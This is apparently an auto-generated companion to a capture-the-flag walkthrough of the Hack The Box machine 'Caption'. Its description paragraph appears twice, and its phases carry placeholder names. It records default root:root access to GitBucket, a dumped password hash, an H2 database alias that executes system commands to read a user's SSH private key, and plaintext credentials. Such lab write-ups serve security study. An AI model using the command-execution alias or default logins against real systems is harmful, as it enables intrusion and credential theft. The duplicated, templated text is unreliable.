# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E52DD22A2C3DF24F`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Hard/Caption/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Caption/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

d1, Recon port scan 22/tcp ssh 80/tcp http redirect to http://caption.htb 8080/tcp http-proxy By enumerate the web-contents, we find something interesting: for port 80, there is only the Caption Portal Login page, but we don't have any credit. for port 8080, we find a path /root we can find its role in GitBucket, but we could not find anything from that. Besides that ,we still don't have any credit to login. So crazy, when I try to use the default credit root:root, we successfully login. Then we can find two repositories root/Logservice and root/Caption-Portal and we need to enumerate all the configs and find some useful credit. I guess there would be another sub-domain for the service Logservice. Very sad, there is nothing useful. And we find another interesting page http://caption.htb:8080/admin/dbviewer So I guess it would be our credit hash $pbkdf2-sha256$100000$O5zdxA5m9ZtnSSMnUfXK4

## Concept

d1, Recon port scan 22/tcp ssh 80/tcp http redirect to http://caption.htb 8080/tcp http-proxy By enumerate the web-contents, we find something interesting: for port 80, there is only the Caption Portal Login page, but we don't have any credit. for port 8080, we find a path /root we can find its role in GitBucket, but we could not find anything from that. Besides that ,we still don't have any credit to login. So crazy, when I try to use the default credit root:root, we successfully login. Then we can find two repositories root/Logservice and root/Caption-Portal and we need to enumerate all the configs and find some useful credit. I guess there would be another sub-domain for the service Logservice. Very sad, there is nothing useful. And we find another interesting page http://caption.htb:8080/admin/dbviewer So I guess it would be our credit hash $pbkdf2-sha256$100000$O5zdxA5m9ZtnSSMnUfXK4

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
|GITBUCKET_VERSION|4.40.0|
|GITBUCKET_HOME|/home/margo/.gitbucket|
|DATABASE_URL|jdbc:h2:/home/margo/.gitbucket/data;MVCC=trueGitBucket is using the embedded H2 database. It's recommended that you [configure GitBucket to use an external database](https://github.com/gitbucket/gitbucket/wiki/External-database-configuration) if you're running GitBucket in a production environment.|

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
|USER_NAME|MAIL_ADDRESS|PASSWORD|ADMINISTRATOR|URL|REGISTERED_DATE|UPDATED_DATE|LAST_LOGIN_DATE|IMAGE|GROUP_ACCOUNT|FULL_NAME|REMOVED|DESCRIPTION|
|---|---|---|---|---|---|---|---|---|---|---|---|---|
|root|root@caption.htb|$pbkdf2-sha256$100000$O5zdxA5m9ZtnSSMnUfXK4zw9j/8WgKxo9ItXxVIPw3s=$xUd/Zorr75r/yWR9IXkW7TJlLXuEH+3U1uMAm37cBMk=|true|http://caption.htb|2024-03-08 03:01:05.0|2024-03-08 04:16:07.215|2024-09-15 07:54:33.255||false|Administrator|false|clob1: 'Caption Networks'|

|gitbucket-core|4.40.0|
|gist|4.23.0|
|emoji|4.6.0|
|notifications|1.11.0|
|pages|1.10.0|

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
CREATE ALIAS REVEXEC AS $$ 
String shellexec(String cmd) throws java.io.IOException { 
    java.util.Scanner s = new java.util.Scanner(
        Runtime.getRuntime().exec(cmd).getInputStream()
    ).useDelimiter("\\A"); 
    return s.hasNext() ? s.next() : ""; 
} 
$$;

CALL REVEXEC('cat /home/margo/.ssh/id_ecdsa ');

Then we can get our id_rsa (ssh credit).

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
netstat -ntlp
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 127.0.0.1:9090          0.0.0.0:*               LISTEN      -                   
tcp        0      0 {target_ip}:53           0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:8080            0.0.0.0:*               LISTEN      1310/java           
tcp        0      0 127.0.0.1:6082          0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:6081          0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:3923          0.0.0.0:*               LISTEN      1311/python3        
tcp        0      0 127.0.0.1:8000          0.0.0.0:*               LISTEN      1312/python3        
tcp6

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
- func main() {
-     handler := &LogServiceHandler{}
-     processor := log_service.NewLogServiceProcessor(handler)
-     transport, err := thrift.NewTServerSocket(":9090")
-     if err != nil {
-         log.Fatalf("Error creating transport: %v", err)
-     }

-     server := thrift.NewTSimpleServer4(processor, transport, thrift.NewTTransportFactory(), thrift.NewTBinaryProtocolFactoryDefault())
-     log.Println("Starting the server...")
-     if err := server.Serve(); err != nil {
-         log.Fatalf("Error occurred while serving: %v", err)
-     }
- }

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
username == 'margo' and password == 'vFr&cS2#0!'
username == 'admin' and password == 'cFgjE@0%l0'

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Hard/Caption/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Caption/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
